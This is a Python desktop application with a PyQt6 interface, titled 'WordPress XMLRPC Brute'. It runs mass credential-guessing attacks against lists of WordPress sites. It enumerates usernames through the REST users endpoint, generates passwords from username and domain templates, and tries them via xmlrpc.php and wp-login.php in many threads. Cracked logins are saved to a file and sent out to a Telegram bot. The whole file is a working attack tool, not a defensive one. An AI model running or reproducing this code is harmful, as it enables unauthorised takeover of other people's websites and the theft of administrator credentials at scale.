import os
import re
import sys
import html
import time
import queue
import threading
from pathlib import Path

import httpx
import tldextract
from dotenv import load_dotenv

from PyQt6.QtCore import Qt, QObject, QThread, pyqtSignal
from PyQt6.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
    QGridLayout, QLabel, QLineEdit, QPushButton, QPlainTextEdit,
    QFileDialog, QCheckBox, QSpinBox, QFrame,
)

load_dotenv(override=True)

BASE_DIR = (
    Path(sys.executable).parent
    if getattr(sys, "frozen", False)
    else Path(__file__).resolve().parent
)
os.chdir(BASE_DIR)

ASCII_ART = (
    "  ▄▄▄▄▄     ▄▄▄             ▄▄▄   \n"
    " ██▀▀▀▀█▄  █▀██  ██  ██▀▀  ██▀▀█▄ \n"
    " ▀██▄  ▄▀    ██  ██  ██    ██ ▄█▀ \n"
    "   ▀██▄▄     ██  ██  ██    ██▀▀█▄ \n"
    " ▄   ▀██▄    ██▄ ██▄ ██  ▄ ██  ▄█ \n"
    " ▀██████▀    ▀████▀███▀  ▀██████▀"
)

XMLRPC_TEMPLATE = (
    "<methodCall><methodName>wp.getUsersBlogs</methodName>"
    "<params><param><value>{}</value></param>"
    "<param><value>{}</value></param></params></methodCall>"
)

USER_DONT_EXIST_TEXTS = [
    "<strong>Error:</strong> The username <strong>{}</strong> is not registered on this site.",
    "<p><strong>\u062e\u0637\u0623:</strong> \u0627\u0633\u0645 \u0627\u0644\u0645\u0633\u062a\u062e\u062f\u0645 <strong>{}</strong> \u063a\u064a\u0631 \u0645\u0633\u062c\u0651\u0644 \u0639\u0644\u0649 \u0647\u0630\u0627 \u0627\u0644\u0645\u0648\u0642\u0639. \u0625\u0630\u0627 \u0644\u0645 \u062a\u0643\u0646 \u0645\u062a\u0623\u0643\u062f\u064b\u0627 \u0645\u0646 \u0627\u0633\u0645 \u0627\u0644\u0645\u0633\u062a\u062e\u062f\u0645 \u0627\u0644\u062e\u0627\u0635 \u0628\u0643\u060c \u0641\u062c\u0631\u0651\u0628 \u0639\u0646\u0648\u0627\u0646 \u0628\u0631\u064a\u062f\u0643 \u0627\u0644\u0625\u0644\u0643\u062a\u0631\u0648\u0646\u064a \u0628\u062f\u0644\u064b\u0627 \u0645\u0646 \u0630\u0644\u0643.</p>",
    "<strong>B\u0142\u0105d:</strong> brak <strong>{}</strong> w\u015br\u00f3d zarejestrowanych w witrynie u\u017cytkownik\u00f3w.",
    "<strong>Erreur :</strong> l\u2019identifiant <strong>{}</strong> n\u2019est pas inscrit sur ce site.",
    "<strong>\u30a8\u30e9\u30fc:</strong> \u30e6\u30fc\u30b6\u30fc\u540d <strong>{}</strong> \u306f\u3001\u3053\u306e\u30b5\u30a4\u30c8\u306b\u767b\u9332\u3055\u308c\u3066\u3044\u307e\u305b\u3093",
    "<strong>Erro:</strong> o usu\u00e1rio <strong>{}</strong> n\u00e3o est\u00e1 cadastrado neste site.",
    "<strong>Gre\u0161ka:</strong> Korisni\u010dko ime <strong>{}</strong> nije registrovano na ovom sajtu.",
]


def _basic_headers(url: str) -> dict:
    h = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
    }
    if url.startswith("https"):
        h.update({
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-User": "?1",
            "Te": "trailers",
        })
    return h


def _wp_login_headers(url: str) -> dict:
    h = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "Content-Type": "application/x-www-form-urlencoded",
        "Upgrade-Insecure-Requests": "1",
    }
    if url.startswith("https"):
        h.update({
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-User": "?1",
            "Te": "trailers",
        })
    return h


def get_full_domain(url: str) -> str:
    try:
        ex = tldextract.extract(url)
        sub = ex.subdomain
        dom = getattr(ex, "top_domain_under_public_suffix", "") or ex.registered_domain
        return f"{sub}.{dom}" if sub else dom
    except Exception:
        return ""


def get_pure_hostname(url: str) -> str:
    try:
        ex = tldextract.extract(url)
        return ex.domain if isinstance(ex.domain, str) and ex.fqdn != "" else ""
    except Exception:
        return ""


def get_pure_subdomain(url: str) -> str:
    try:
        sub = tldextract.extract(url).subdomain.split(".")[-1]
        return sub if len(sub) > 3 else ""
    except Exception:
        return ""


def correct_homepage(domain: str, url: str) -> str:
    if url.endswith(domain + "/"):
        return url
    if url.endswith(domain):
        return url + "/"
    if url.endswith(domain + "/index.php/"):
        return url.replace(url, "/index.php/")
    tail = url.split(domain, 1)[1] if domain in url else ""
    return url.replace(tail, "/") if tail else url + "/"


def check_live(domain: str) -> dict:
    for scheme in ("https", "http"):
        try:
            url = f"{scheme}://{domain}"
            with httpx.Client(http2=True, verify=False) as c:
                r = c.get(url, headers=_basic_headers(url), timeout=30, follow_redirects=True)
                if r.is_success:
                    cur = str(r.url)
                    if not cur.endswith("/"):
                        cur += "/"
                    return {"success": True, "url": cur, "page": r.text, "status_code": r.status_code}
        except Exception:
            continue
    return {"success": False}


def check_xmlrpc_page_validity(url: str) -> dict:
    xmlrpc = url + "xmlrpc.php"
    try:
        with httpx.Client(http2=True, verify=False) as c:
            r = c.get(xmlrpc, headers=_basic_headers(url), timeout=20)
        if "XML-RPC server accepts POST requests only" in r.text:
            return {"success": True, "xmlrpc_url": xmlrpc}
        return {"success": False}
    except Exception as e:
        return {"success": False, "error": str(e)}


def check_secprot(data: str) -> dict:
    try:
        m = re.search(r'<span class="secprot-answer">(.*?)</span>', data)
        return {"success": True, "ans": m.group(1)}
    except Exception:
        return {"success": False}


def wp_login_scrap(data: str) -> dict:
    try:
        btn = re.search(r'type="submit".*value="(.*?)"', data).group(1)
        redir = re.search(r'name="redirect_to".*value="(.*?)"', data).group(1)
        cookie = re.search(r'name="testcookie".*value="(.*?)"', data).group(1)
        out = {"success": True, "value": [btn, redir, cookie], "page_source": data}
        sp = check_secprot(data)
        if sp["success"]:
            out["secprot-code"] = sp["ans"]
        return out
    except Exception:
        return {"success": False}


def check_login_page_validity(url: str) -> dict:
    login_url = url + "wp-login.php"
    try:
        with httpx.Client(http2=True, verify=False) as c:
            r = c.get(login_url, headers=_basic_headers(url), timeout=20)
        out = wp_login_scrap(r.text)
        out["login_url"] = login_url
        return out
    except Exception as e:
        return {"success": False, "error": str(e)}


def get_wp_username(url: str, ctx) -> list:
    user_json_url = url + "wp-json/wp/v2/users"
    slugs = []
    try:
        with httpx.Client(http2=True, verify=False) as c:
            try:
                data = c.get(user_json_url, headers=_basic_headers(user_json_url), timeout=15).json()
                if isinstance(data, list):
                    for row in data:
                        if isinstance(row, dict):
                            slug = row.get("slug")
                            if isinstance(slug, str) and slug:
                                slugs.append(slug)
            except Exception:
                pass
    except Exception:
        pass
    slugs.append("admin")
    return list({s for s in slugs if isinstance(s, str)})


def check_content(content: str) -> bool:
    return "<name>isAdmin</name>" in content or "<boolean>1</boolean>" in content


def wp_prepare_usernames(users: list, url: str) -> list:
    new_users = [u for u in users if isinstance(u, str)]
    if not new_users:
        new_users.extend(["admin", "administrator"])
    else:
        new_users.append("admin")
    dom = get_pure_hostname(url)
    if dom:
        new_users.append(dom)
    sub = get_pure_subdomain(url)
    if sub:
        new_users.append(sub)
    return list({u.lower() for u in new_users if isinstance(u, str)})


def wp_prepare_passwords(url: str, usernames: list, raw: str) -> list:
    buf = ""
    for u in usernames:
        if not isinstance(u, str):
            continue
        buf += (
            raw.replace("[USER-CAP]", u.capitalize())
               .replace("[USER-UPP]", u.upper())
               .replace("[USER-TIT]", u.title())
               .replace("[USER-LOW]", u.lower())
            + "\n"
        )
    dom = get_pure_hostname(url)
    if dom:
        buf = (
            buf.replace("[DOM-CAP]", dom.capitalize())
               .replace("[DOM-UPP]", dom.upper())
               .replace("[DOM-TIT]", dom.title())
               .replace("[DOM-LOW]", dom.lower())
        )
    sub = get_pure_subdomain(url)
    if sub:
        buf = (
            buf.replace("[SUB-CAP]", sub.capitalize())
               .replace("[SUB-UPP]", sub.upper())
               .replace("[SUB-TIT]", sub.title())
               .replace("[SUB-LOW]", sub.lower())
        )
    skip = ("[SUB-", "[DOM-", "[USER-")
    out = [p for p in buf.splitlines() if p and not any(s in p for s in skip)]
    out.extend(u for u in usernames if isinstance(u, str))
    return list(set(out))


def send_telegram(ctx, log: str):
    if not ctx.token or not ctx.chat_id:
        return
    try:
        httpx.post(
            f"https://api.telegram.org/bot{ctx.token}/sendMessage",
            data={"chat_id": ctx.chat_id, "text": "wp-log=>" + log},
            timeout=20, verify=False,
        )
    except Exception:
        pass


def send_xmlrpc_passwds(xmlrpc_url: str, users: list, passwds: list, ctx) -> str:
    ctx.log(f"[Brute]  {xmlrpc_url}", "brute")
    with httpx.Client(http2=True, verify=False) as c:
        for user in users:
            for pwd in passwds:
                if ctx.stop_event.is_set():
                    return ""
                if ctx.show_log:
                    ctx.log(f"[try] {user}:{pwd}", "info")
                body = XMLRPC_TEMPLATE.format(user, pwd)
                try:
                    r = c.post(xmlrpc_url, content=body, timeout=20)
                except Exception:
                    continue
                if "<head><title>Not Acceptable!</title></head>" in r.text:
                    return "do-login"
                if check_content(r.text):
                    log = f"{xmlrpc_url.replace('xmlrpc.php', 'wp-login.php')}|{user}|{pwd}"
                    ctx.log(f"[VALID]  {log}", "valid")
                    ctx.output.write("wp-brute", log)
                    send_telegram(ctx, log)
                    ctx.inc("valid")
    return ""


def send_wp_login_password(url: str, users: list, passwds: list, ctx):
    ctx.log(f"[Brute]  {url}", "brute")
    with httpx.Client(http2=True, verify=False) as c:
        login_url = url + "wp-login.php"
        try:
            r = c.get(login_url, headers=_basic_headers(url), timeout=20)
        except Exception:
            return
        page = wp_login_scrap(r.text)
        page["login_url"] = login_url
        if not page["success"]:
            return
        login_url = page["login_url"]
        headers = _wp_login_headers(login_url)
        headers["Referer"] = login_url
        for user in users:
            for pwd in passwds:
                if ctx.stop_event.is_set():
                    return
                if ctx.show_log:
                    ctx.log(f"[try] {user}:{pwd}", "info")
                data = {
                    "log": user, "pwd": pwd,
                    "wp-submit": page["value"][0],
                    "redirect_to": page["value"][1],
                    "testcookie": page["value"][2],
                }
                if page.get("secprot-code"):
                    data["secprot-code"] = page["secprot-code"]
                try:
                    r2 = c.post(login_url, headers=headers, data=data, timeout=15)
                except Exception:
                    continue
                if r2.next_request is not None and "wp-admin" in str(r2.next_request.url):
                    log = f"{login_url}|{user}|{pwd}"
                    ctx.log(f"[VALID]  {log}", "valid")
                    ctx.output.write("wp-brute", log)
                    send_telegram(ctx, log)
                    ctx.inc("valid")
                    break
                if "Unknown username. Check again or try your email address.<br" in r2.text:
                    break
                if any(t.format(user) in r2.text for t in USER_DONT_EXIST_TEXTS):
                    break


def do_brute(domain: str, ctx):
    if ctx.stop_event.is_set():
        return
    ctx.inc("checked")
    ctx.log(f"[Checking] {domain}", "check")

    live = check_live(domain)
    if not live["success"]:
        ctx.output.write("dead", domain)
        ctx.inc("dead")
        ctx.log(f"[dead]   {domain}", "dead")
        return

    cur_url = live["url"]
    if domain not in cur_url:
        domain = get_full_domain(cur_url)
    home = correct_homepage(domain, cur_url)

    xml_ok = check_xmlrpc_page_validity(home)
    login_ok = check_login_page_validity(home)

    slugs = get_wp_username(home, ctx)
    users = wp_prepare_usernames(slugs, home)
    passwds = wp_prepare_passwords(cur_url, users, ctx.password_raw)

    did_brute = False
    if xml_ok["success"]:
        did_brute = True
        res = send_xmlrpc_passwds(xml_ok["xmlrpc_url"], users, passwds, ctx)
        if res == "do-login" and login_ok["success"]:
            send_wp_login_password(home, users, passwds, ctx)

    if not did_brute and login_ok["success"]:
        did_brute = True
        send_wp_login_password(home, users, passwds, ctx)

    if not did_brute:
        ctx.output.write("not_vuln", domain)
        ctx.inc("not_vuln")
        ctx.log(f"[no-vec] {domain}", "not_vuln")


class Signals(QObject):
    log = pyqtSignal(str, str)
    stats = pyqtSignal(dict)
    finished = pyqtSignal()


class OutputFiles:
    def __init__(self):
        os.makedirs("result", exist_ok=True)
        self.lock = threading.Lock()
        self._dead = open("result/dead_domain.txt", "a", encoding="utf-8")
        self._nv = open("result/not_vuln.txt", "a", encoding="utf-8")
        self._brute = open("result/wp-brute.txt", "a", encoding="utf-8")

    def write(self, which: str, text: str):
        with self.lock:
            f = {"dead": self._dead, "not_vuln": self._nv, "wp-brute": self._brute}[which]
            f.write(text + "\n")
            f.flush()

    def close(self):
        for f in (self._dead, self._nv, self._brute):
            try:
                f.close()
            except Exception:
                pass


class RuntimeContext:
    def __init__(self, signals: Signals, stop_event: threading.Event):
        self.signals = signals
        self.stop_event = stop_event
        self.stats = {"checked": 0, "dead": 0, "valid": 0, "not_vuln": 0}
        self.stats_lock = threading.Lock()
        self.output = OutputFiles()
        self.password_raw = ""
        self.token = ""
        self.chat_id = ""
        self.show_log = False

    def log(self, msg: str, level: str = "info"):
        self.signals.log.emit(msg, level)

    def inc(self, key: str):
        with self.stats_lock:
            self.stats[key] += 1
            snap = dict(self.stats)
        self.signals.stats.emit(snap)


class BruteRunner(QThread):
    def __init__(self, sites: list, ctx: RuntimeContext, thread_count: int):
        super().__init__()
        self.sites = list(sites)
        self.ctx = ctx
        self.thread_count = thread_count

    def run(self):
        q: queue.Queue = queue.Queue()
        for s in self.sites:
            q.put(s)

        def worker():
            while not self.ctx.stop_event.is_set():
                try:
                    site = q.get_nowait()
                except queue.Empty:
                    return
                try:
                    do_brute(site, self.ctx)
                except Exception as e:
                    self.ctx.log(f"[ERR] {site}: {e}", "error")

        threads = []
        for _ in range(self.thread_count):
            t = threading.Thread(target=worker, daemon=True)
            t.start()
            threads.append(t)
            time.sleep(0.05)

        for t in threads:
            t.join()

        self.ctx.signals.finished.emit()


STYLESHEET = """
* {
    font-family: "Segoe UI", "Inter", system-ui, sans-serif;
    color: #e8ecf0;
}
QMainWindow, QWidget#root {
    background: #14171c;
}
QLabel#asciiArt {
    font-family: "JetBrains Mono", "Cascadia Mono", "Consolas", monospace;
    font-size: 15px;
    color: #f0b840;
    background: transparent;
    letter-spacing: 0;
}
QLabel#title {
    font-size: 16px;
    font-weight: 600;
    color: #e8ecf0;
    letter-spacing: 0.4px;
}
QLabel#subtitle {
    font-size: 12px;
    color: #8a919e;
    letter-spacing: 0.6px;
}
QLabel#status {
    font-size: 13px;
    font-weight: 600;
    color: #a8b0bc;
    letter-spacing: 0.6px;
}
QLabel#sectionHeader {
    font-size: 12px;
    font-weight: 700;
    letter-spacing: 2px;
    color: #a8b0bc;
}
QLabel#fieldLabel {
    font-size: 13px;
    color: #a8b0bc;
    letter-spacing: 0.3px;
}
QLineEdit, QSpinBox {
    background: #1e2228;
    border: 1px solid #363d48;
    border-radius: 3px;
    padding: 8px 11px;
    color: #e8ecf0;
    font-size: 14px;
    selection-background-color: #4a6270;
}
QLineEdit:focus, QSpinBox:focus {
    border: 1px solid #f0b840;
    background: #21262d;
}
QLineEdit:disabled, QSpinBox:disabled {
    color: #6a7280;
    background: #181c21;
}
QSpinBox::up-button, QSpinBox::down-button {
    background: #1e2228;
    border: none;
    width: 18px;
}
QSpinBox::up-button:hover, QSpinBox::down-button:hover {
    background: #2c333d;
}
QSpinBox::up-arrow {
    image: none;
    border-left: 5px solid transparent;
    border-right: 5px solid transparent;
    border-bottom: 6px solid #a8b0bc;
    width: 0; height: 0;
}
QSpinBox::down-arrow {
    image: none;
    border-left: 5px solid transparent;
    border-right: 5px solid transparent;
    border-top: 6px solid #a8b0bc;
    width: 0; height: 0;
}
QPushButton {
    background: #232a33;
    border: 1px solid #363d48;
    border-radius: 3px;
    padding: 9px 16px;
    color: #e8ecf0;
    font-size: 14px;
    font-weight: 500;
}
QPushButton:hover { background: #2c343f; border-color: #4a5360; }
QPushButton:pressed { background: #1c2128; }
QPushButton:disabled {
    color: #5a6270;
    background: #1a1e24;
    border-color: #262b33;
}
QPushButton#primary {
    background: #f0b840;
    border: 1px solid #f0b840;
    color: #0e1116;
    font-weight: 700;
    letter-spacing: 0.6px;
}
QPushButton#primary:hover { background: #ffcc55; border-color: #ffcc55; }
QPushButton#primary:pressed { background: #d4a04a; }
QPushButton#primary:disabled {
    background: #4a3a1c;
    border-color: #4a3a1c;
    color: #8a7244;
}
QPushButton#danger { color: #f08080; border-color: #4a2e2e; }
QPushButton#danger:hover { background: #2e1e1e; border-color: #6a3a3a; }
QPushButton#danger:disabled { color: #5a4040; border-color: #2e2424; background: #1a1e24; }
QPushButton#small { padding: 7px 12px; font-size: 13px; }
QPlainTextEdit {
    background: #0a0d12;
    color: #e8ecf0;
    border: 1px solid #262b33;
    border-radius: 3px;
    padding: 14px;
    font-family: "JetBrains Mono", "Cascadia Code", "Consolas", monospace;
    font-size: 14px;
    selection-background-color: #3d5a63;
}
QCheckBox {
    color: #c8ced8;
    font-size: 13px;
    font-weight: 500;
    spacing: 10px;
    padding: 4px 2px;
    min-height: 26px;
}
QCheckBox::indicator {
    width: 20px; height: 20px;
    border: 2px solid #4a5360;
    border-radius: 3px;
    background: #1e2228;
}
QCheckBox::indicator:hover { border-color: #7a8290; }
QCheckBox::indicator:checked {
    background: #f0b840;
    border-color: #f0b840;
}
QFrame#divider { background: #2a303a; max-height: 1px; border: none; }
QFrame#statChip {
    background: #1e2228;
    border: 1px solid #2a303a;
    border-radius: 3px;
}
QLabel#chipLabel {
    font-size: 11px;
    font-weight: 700;
    letter-spacing: 1.8px;
    color: #a8b0bc;
}
QLabel#chipValue {
    font-family: "JetBrains Mono", "Consolas", monospace;
    font-size: 28px;
    font-weight: 700;
    color: #e8ecf0;
}
QLabel#chipValueValid { color: #f0b840; }
QLabel#chipValueDead { color: #a05a5a; }
QScrollBar:vertical {
    background: #14171c; width: 12px; margin: 0;
}
QScrollBar::handle:vertical {
    background: #363d48; border-radius: 5px; min-height: 36px;
}
QScrollBar::handle:vertical:hover { background: #4a5360; }
QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical {
    background: none; height: 0;
}
QScrollBar::add-page:vertical, QScrollBar::sub-page:vertical {
    background: none;
}
"""


class StatChip(QFrame):
    def __init__(self, label: str, value_style: str = "chipValue"):
        super().__init__()
        self.setObjectName("statChip")
        self.setMinimumWidth(120)
        v = QVBoxLayout(self)
        v.setContentsMargins(14, 10, 14, 12)
        v.setSpacing(4)
        self.lbl = QLabel(label.upper())
        self.lbl.setObjectName("chipLabel")
        self.val = QLabel("0")
        self.val.setObjectName(value_style)
        v.addWidget(self.lbl)
        v.addWidget(self.val)

    def set(self, n: int):
        self.val.setText(str(n))


LOG_COLORS = {
    "info":     "#96a0ae",
    "check":    "#b8c0cc",
    "brute":    "#7dd8c4",
    "valid":    "#f0b840",
    "success":  "#8ee08e",
    "error":    "#f08080",
    "dead":     "#7a8290",
    "not_vuln": "#8a919e",
    "stop":     "#f08080",
}


class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("SWB · WordPress XMLRPC Brute")
        self.resize(1180, 800)
        self.setMinimumSize(960, 640)

        self.signals = Signals()
        self.signals.log.connect(self.on_log)
        self.signals.stats.connect(self.on_stats)
        self.signals.finished.connect(self.on_finished)

        self.runner = None
        self.ctx = None

        self._build_ui()
        self._load_defaults()

    def _build_ui(self):
        root = QWidget()
        root.setObjectName("root")
        self.setCentralWidget(root)

        outer = QVBoxLayout(root)
        outer.setContentsMargins(0, 0, 0, 0)
        outer.setSpacing(0)

        header = QWidget()
        hl = QHBoxLayout(header)
        hl.setContentsMargins(20, 14, 20, 14)
        hl.setSpacing(28)

        art = QLabel(ASCII_ART)
        art.setObjectName("asciiArt")
        hl.addWidget(art)

        right = QVBoxLayout()
        right.setSpacing(2)
        title = QLabel("WordPress XMLRPC Brute")
        title.setObjectName("title")
        subtitle = QLabel("mass credential checker · xmlrpc + wp-login")
        subtitle.setObjectName("subtitle")
        right.addWidget(title)
        right.addWidget(subtitle)
        right.addStretch()
        hl.addLayout(right)

        hl.addStretch()

        self.status_lbl = QLabel("● IDLE")
        self.status_lbl.setObjectName("status")
        hl.addWidget(self.status_lbl)

        outer.addWidget(header)

        div = QFrame()
        div.setObjectName("divider")
        outer.addWidget(div)

        body = QWidget()
        bl = QVBoxLayout(body)
        bl.setContentsMargins(20, 18, 20, 18)
        bl.setSpacing(14)

        cfg_head = QLabel("CONFIG")
        cfg_head.setObjectName("sectionHeader")
        bl.addWidget(cfg_head)

        grid = QGridLayout()
        grid.setHorizontalSpacing(12)
        grid.setVerticalSpacing(10)
        grid.setColumnStretch(1, 1)

        grid.addWidget(self._fl("SITES FILE"), 0, 0)
        self.sites_edit = QLineEdit()
        self.sites_edit.setPlaceholderText("path/to/sites.txt")
        grid.addWidget(self.sites_edit, 0, 1)
        b1 = QPushButton("BROWSE")
        b1.setObjectName("small")
        b1.clicked.connect(self.browse_sites)
        grid.addWidget(b1, 0, 2)

        grid.addWidget(self._fl("PASSWORDS"), 1, 0)
        self.pass_edit = QLineEdit()
        self.pass_edit.setPlaceholderText("pass.txt")
        grid.addWidget(self.pass_edit, 1, 1)
        b2 = QPushButton("BROWSE")
        b2.setObjectName("small")
        b2.clicked.connect(self.browse_passwords)
        grid.addWidget(b2, 1, 2)

        grid.addWidget(self._fl("THREADS"), 2, 0)
        self.threads_spin = QSpinBox()
        self.threads_spin.setRange(1, 100)
        self.threads_spin.setValue(8)
        self.threads_spin.setFixedWidth(96)
        grid.addWidget(self.threads_spin, 2, 1, Qt.AlignmentFlag.AlignLeft)

        grid.addWidget(self._fl("TELEGRAM"), 3, 0)
        tg_row = QHBoxLayout()
        tg_row.setSpacing(10)
        self.token_edit = QLineEdit()
        self.token_edit.setPlaceholderText("bot token")
        self.chat_edit = QLineEdit()
        self.chat_edit.setPlaceholderText("chat id")
        self.chat_edit.setFixedWidth(160)
        tg_row.addWidget(self.token_edit, 1)
        tg_row.addWidget(self.chat_edit, 0)
        tg_w = QWidget()
        tg_w.setLayout(tg_row)
        tg_row.setContentsMargins(0, 0, 0, 0)
        grid.addWidget(tg_w, 3, 1, 1, 2)

        bl.addLayout(grid)

        opt_row = QHBoxLayout()
        opt_row.setSpacing(24)
        opt_row.setContentsMargins(0, 4, 0, 4)
        self.verbose_cb = QCheckBox("Verbose")
        self.autoscroll_cb = QCheckBox("Auto-scroll")
        self.autoscroll_cb.setChecked(True)
        opt_row.addWidget(self.verbose_cb)
        opt_row.addWidget(self.autoscroll_cb)
        opt_row.addStretch()
        bl.addLayout(opt_row)

        act = QHBoxLayout()
        act.setSpacing(10)
        act.addStretch()
        self.clear_btn = QPushButton("CLEAR LOG")
        self.clear_btn.setObjectName("small")
        self.clear_btn.clicked.connect(self.clear_log)
        act.addWidget(self.clear_btn)
        self.start_btn = QPushButton("START")
        self.start_btn.setObjectName("primary")
        self.start_btn.clicked.connect(self.start_run)
        act.addWidget(self.start_btn)
        self.stop_btn = QPushButton("STOP")
        self.stop_btn.setObjectName("danger")
        self.stop_btn.setEnabled(False)
        self.stop_btn.clicked.connect(self.stop_run)
        act.addWidget(self.stop_btn)
        bl.addLayout(act)

        stats_row = QHBoxLayout()
        stats_row.setSpacing(12)
        self.chip_checked = StatChip("checked")
        self.chip_dead = StatChip("dead", "chipValueDead")
        self.chip_valid = StatChip("valid", "chipValueValid")
        self.chip_nv = StatChip("not_vuln")
        for c in (self.chip_checked, self.chip_dead, self.chip_valid, self.chip_nv):
            stats_row.addWidget(c)
        stats_row.addStretch()
        bl.addLayout(stats_row)

        self.log_view = QPlainTextEdit()
        self.log_view.setReadOnly(True)
        self.log_view.setMaximumBlockCount(5000)
        self.log_view.setPlaceholderText("// waiting for a run")
        bl.addWidget(self.log_view, 1)

        outer.addWidget(body, 1)

    @staticmethod
    def _fl(text: str) -> QLabel:
        lbl = QLabel(text)
        lbl.setObjectName("fieldLabel")
        lbl.setFixedWidth(110)
        return lbl

    def _load_defaults(self):
        self.pass_edit.setText("pass.txt")
        t = os.getenv("THREAD")
        if t and t.isdigit():
            self.threads_spin.setValue(max(1, min(100, int(t))))
        self.token_edit.setText(os.getenv("TOKEN") or "")
        self.chat_edit.setText(os.getenv("CHAT_ID") or "")

    def browse_sites(self):
        path, _ = QFileDialog.getOpenFileName(self, "Select sites file", "", "Text (*.txt);;All (*.*)")
        if path:
            self.sites_edit.setText(path)

    def browse_passwords(self):
        path, _ = QFileDialog.getOpenFileName(self, "Select passwords file", "", "Text (*.txt);;All (*.*)")
        if path:
            self.pass_edit.setText(path)

    def clear_log(self):
        self.log_view.clear()

    def start_run(self):
        sites_path = self.sites_edit.text().strip()
        pass_path = self.pass_edit.text().strip()

        if not sites_path or not Path(sites_path).is_file():
            self.on_log("sites file missing or invalid", "error")
            return
        if not pass_path or not Path(pass_path).is_file():
            self.on_log("passwords file missing or invalid", "error")
            return

        try:
            raw_pass = Path(pass_path).read_text(encoding="utf-8")
        except Exception as e:
            self.on_log(f"cannot read passwords: {e}", "error")
            return

        sites = []
        for line in Path(sites_path).read_text(encoding="utf-8").splitlines():
            d = get_full_domain(line.strip())
            if d:
                sites.append(d)

        if not sites:
            self.on_log("no valid sites in file", "error")
            return

        self.ctx = RuntimeContext(self.signals, threading.Event())
        self.ctx.password_raw = raw_pass
        self.ctx.token = self.token_edit.text().strip()
        self.ctx.chat_id = self.chat_edit.text().strip()
        self.ctx.show_log = self.verbose_cb.isChecked()

        self.runner = BruteRunner(sites, self.ctx, self.threads_spin.value())

        self.start_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)
        self.status_lbl.setText(f"● RUNNING · 0/{len(sites)}")
        self.on_log(f"run started · {len(sites)} sites · {self.threads_spin.value()} threads", "success")

        self.runner.start()

    def stop_run(self):
        if self.ctx:
            self.ctx.stop_event.set()
            self.on_log("stop signal sent · waiting for in-flight requests", "stop")
            self.stop_btn.setEnabled(False)

    def on_log(self, msg: str, level: str):
        ts = time.strftime("%H:%M:%S")
        color = LOG_COLORS.get(level, "#e8ecf0")
        safe = html.escape(msg)
        self.log_view.appendHtml(
            f'<span style="color:#5a6270">[{ts}]</span> '
            f'<span style="color:{color}">{safe}</span>'
        )
        if self.autoscroll_cb.isChecked():
            self.log_view.verticalScrollBar().setValue(
                self.log_view.verticalScrollBar().maximum()
            )

    def on_stats(self, stats: dict):
        self.chip_checked.set(stats.get("checked", 0))
        self.chip_dead.set(stats.get("dead", 0))
        self.chip_valid.set(stats.get("valid", 0))
        self.chip_nv.set(stats.get("not_vuln", 0))

    def on_finished(self):
        self.start_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        stopped = self.ctx and self.ctx.stop_event.is_set()
        self.status_lbl.setText("● STOPPED" if stopped else "● DONE")
        self.on_log("run finished" + (" (stopped)" if stopped else ""),
                    "stop" if stopped else "success")
        if self.ctx:
            self.ctx.output.close()
            self.ctx = None
        self.runner = None

    def closeEvent(self, event):
        if self.ctx:
            self.ctx.stop_event.set()
        if self.runner:
            self.runner.wait(3000)
        if self.ctx:
            try:
                self.ctx.output.close()
            except Exception:
                pass
        event.accept()


def main():
    app = QApplication(sys.argv)
    app.setStyleSheet(STYLESHEET)
    w = MainWindow()
    w.show()
    sys.exit(app.exec())


if __name__ == "__main__":
    main()